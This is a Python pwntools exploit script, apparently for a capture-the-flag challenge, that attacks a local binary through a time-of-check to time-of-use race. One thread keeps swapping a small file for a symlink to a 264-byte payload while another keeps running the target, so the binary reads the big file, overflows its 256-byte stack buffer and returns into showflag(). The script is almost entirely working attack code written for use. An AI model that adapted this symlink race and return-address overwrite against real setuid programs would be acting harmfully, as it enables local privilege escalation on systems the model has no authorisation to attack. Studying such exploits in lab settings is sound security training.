#!/usr/bin/env python3
"""
TOCTOU Race Condition Exploit - AI Enhanced Version
Target: test binary (x86-64)
Vulnerability: Time-of-Check to Time-of-Use race condition

Original exploit: payload.py
Enhanced by: AI Analysis

Attack Strategy:
1. Create small file to pass size check (<255 bytes)
2. Create big file with overflow payload (>255 bytes)
3. Race condition: swap small file with symlink to big file
4. Target binary reads big file content, causing stack overflow
5. Return address overwritten with showflag() -> flag revealed
"""

from pwn import *
import os
import sys
import threading
import time
import subprocess
import argparse

# Configuration
TARGET_BINARY = "./test"
SMALL_FILE = "fake"
BIG_FILE = "big_payload"
FLAG_FILE = "flag"
SHOWFLAG_ADDR = 0x00400716

context.arch = 'amd64'
context.log_level = 'info'

class RaceConditionExploit:
    def __init__(self, target_dir, iterations=1000):
        self.target_dir = target_dir
        self.iterations = iterations
        self.success = False
        self.result = None

        # Change to target directory
        os.chdir(target_dir)

        # Get binary info
        self.elf = ELF('./test', checksec=False)
        self.showflag_addr = self.elf.symbols.get('showflag', SHOWFLAG_ADDR)

        log.info(f"Target binary: {TARGET_BINARY}")
        log.info(f"showflag() address: {hex(self.showflag_addr)}")

    def create_small_file(self):
        """Create small file to pass size check (<255 bytes)"""
        content = b'A' * 100
        with open(SMALL_FILE, 'wb') as f:
            f.write(content)
        log.info(f"Created small file: {SMALL_FILE} ({len(content)} bytes)")

    def create_big_file(self):
        """Create big file with overflow payload (>255 bytes)"""
        # Buffer size: 256 bytes
        # Stack layout: buf[256] + saved_rbp(8) + return_addr(8)
        # Total offset to return address: 256 + 8 = 264

        payload = b'A' * 256           # Fill buffer
        payload += b'B' * 8             # Saved RBP
        payload += p64(self.showflag_addr)  # Return address -> showflag()

        with open(BIG_FILE, 'wb') as f:
            f.write(payload)

        log.info(f"Created big file: {BIG_FILE} ({len(payload)} bytes)")
        log.info(f"Return address overwritten with: {hex(self.showflag_addr)}")

    def race_swapper(self, stop_event):
        """
        Thread 1: Continuously swap small file with symlink to big file
        This creates the race condition window
        """
        count = 0
        while not stop_event.is_set() and count < self.iterations:
            try:
                # Remove existing file/symlink
                if os.path.exists(SMALL_FILE) or os.path.islink(SMALL_FILE):
                    os.remove(SMALL_FILE)

                # Create small file (pass check)
                with open(SMALL_FILE, 'wb') as f:
                    f.write(b'A' * 100)

                # Tiny delay
                time.sleep(0.00001)

                # Remove and create symlink to big file (fail check, overflow)
                if os.path.exists(SMALL_FILE):
                    os.remove(SMALL_FILE)
                os.symlink(BIG_FILE, SMALL_FILE)

                # Tiny delay
                time.sleep(0.00001)

                count += 1
            except Exception as e:
                pass

        log.debug(f"Swapper thread completed {count} iterations")

    def race_runner(self, stop_event, result_queue):
        """
        Thread 2: Continuously run target binary
        If race succeeds, showflag() will be called
        """
        count = 0
        while not stop_event.is_set() and count < self.iterations:
            try:
                # Run target binary
                proc = subprocess.Popen(
                    [TARGET_BINARY, SMALL_FILE],
                    stdout=subprocess.PIPE,
                    stderr=subprocess.PIPE
                )
                stdout, stderr = proc.communicate(timeout=1)

                # Check for success (flag output)
                if b'flag{' in stdout or b'flag{' in stderr:
                    log.success(f"Race condition succeeded after {count} attempts!")
                    log.success(f"Output: {stdout.decode()}")
                    result_queue.put(stdout.decode())
                    stop_event.set()
                    return True

                count += 1
            except subprocess.TimeoutExpired:
                proc.kill()
                count += 1
            except Exception as e:
                count += 1

        log.debug(f"Runner thread completed {count} iterations")
        return False

    def exploit(self):
        """Execute the race condition exploit"""
        log.info("="*60)
        log.info("Starting TOCTOU Race Condition Exploit")
        log.info("="*60)

        # Create payload files
        self.create_small_file()
        self.create_big_file()

        # Synchronization
        stop_event = threading.Event()
        result_queue = queue.Queue()

        log.info("Starting race condition threads...")
        log.info(f"Iterations: {self.iterations}")

        # Start threads
        swapper = threading.Thread(target=self.race_swapper, args=(stop_event,))
        runner = threading.Thread(target=self.race_runner, args=(stop_event, result_queue))

        swapper.start()
        time.sleep(0.1)  # Let swapper start first
        runner.start()

        # Wait for completion
        swapper.join(timeout=30)
        runner.join(timeout=30)

        # Check result
        if not result_queue.empty():
            self.success = True
            self.result = result_queue.get()
            log.success("="*60)
            log.success("EXPLOIT SUCCESS!")
            log.success("="*60)
            log.success(f"Flag: {self.result}")
            return True
        else:
            log.warning("Race condition did not succeed within iteration limit")
            log.info("Try increasing iterations or adjusting timing")
            return False

    def cleanup(self):
        """Clean up created files"""
        for f in [SMALL_FILE, BIG_FILE]:
            try:
                if os.path.exists(f) or os.path.islink(f):
                    os.remove(f)
            except:
                pass
        log.info("Cleanup completed")


def main():
    parser = argparse.ArgumentParser(description='TOCTOU Race Condition Exploit')
    parser.add_argument('target_dir', help='Directory containing target binary')
    parser.add_argument('-i', '--iterations', type=int, default=1000,
                        help='Number of race iterations (default: 1000)')
    parser.add_argument('-v', '--verbose', action='store_true',
                        help='Verbose output')

    args = parser.parse_args()

    if args.verbose:
        context.log_level = 'debug'

    # Check target exists
    if not os.path.exists(os.path.join(args.target_dir, 'test')):
        log.error(f"Target binary not found: {os.path.join(args.target_dir, 'test')}")
        sys.exit(1)

    # Run exploit
    try:
        exploit = RaceConditionExploit(args.target_dir, args.iterations)
        exploit.exploit()
    except KeyboardInterrupt:
        log.info("Interrupted by user")
    finally:
        exploit.cleanup()


if __name__ == "__main__":
    import queue  # Python 3 compatibility
    main()
